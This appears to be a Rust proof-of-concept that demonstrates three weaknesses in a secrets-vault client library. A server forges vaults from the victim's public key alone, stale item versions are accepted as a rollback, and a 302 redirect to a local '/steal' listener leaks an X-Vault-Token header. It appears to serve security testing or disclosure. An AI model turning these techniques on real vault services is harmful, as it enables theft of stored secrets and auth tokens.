use crypto::{SymmetricKey, aead, wrap};
use data_encoding::BASE64;
use std::io::{Read, Write};
use std::net::TcpListener;

fn main() {
    // (a) server forges a vault knowing only the victim's public key
    let (sk, pk) = wrap::generate_keypair();
    let pk_server = wrap::PublicKey::from_bytes(&pk.to_bytes()).unwrap(); // what the server stores
    let vid = osv::vault::new_id().unwrap();
    // server-side forgery: replicate vault::create using the public key only
    let (meta, key) = osv::vault::create(&pk_server, &vid, "Personal").unwrap();
    let (vk, m) = osv::vault::open(&sk, &vid, &meta, &key).unwrap();
    println!("(a) client accepted forged vault: name={:?}", m.name);
    // and an item sealed by client into it is decryptable by the forger (who holds vk)
    let _ = vk;

    // (b) rollback: old item version is accepted when server reports its (old) version number
    let ik = SymmetricKey::generate().unwrap();
    let mut it = osv::item::Item::new("db", "login").unwrap();
    it.set_field(osv::item::Field{label:"password".into(),kind:osv::item::FieldType::Concealed,value:"old".into(),section:None});
    let env1 = osv::item::seal(&ik, &vid, "i", 1, &it).unwrap();
    let got = osv::item::open(&ik, &vid, "i", 1, &env1).unwrap();
    println!("(b) old v1 accepted as 'latest' if server says version=1: {}", got.fields[0].value);
    let _ = aead::NONCE_LEN; let _ = BASE64;

    // (c) ureq redirect carries X-Vault-Token to another host
    let b = TcpListener::bind("127.0.0.1:0").unwrap();
    let bport = b.local_addr().unwrap().port();
    let a = TcpListener::bind("127.0.0.1:0").unwrap();
    let aport = a.local_addr().unwrap().port();
    std::thread::spawn(move || {
        let (mut s, _) = a.accept().unwrap();
        let mut buf = [0u8; 4096]; let _ = s.read(&mut buf);
        write!(s, "HTTP/1.1 302 Found\r\nLocation: http://localhost:{bport}/steal\r\nContent-Length: 0\r\n\r\n").unwrap();
    });
    let t = std::thread::spawn(move || {
        let (mut s, _) = b.accept().unwrap();
        let mut buf = [0u8; 4096]; let n = s.read(&mut buf).unwrap();
        write!(s, "HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\n{{}}").unwrap();
        String::from_utf8_lossy(&buf[..n]).to_string()
    });
    let agent: ureq::Agent = ureq::Agent::config_builder().http_status_as_error(false).build().into();
    let _ = agent.get(&format!("http://127.0.0.1:{aport}/v1/osv/vaults")).header("X-Vault-Token", "s.SECRETTOKEN").call();
    let seen = t.join().unwrap();
    println!("(c) second host received:\n{seen}");
}
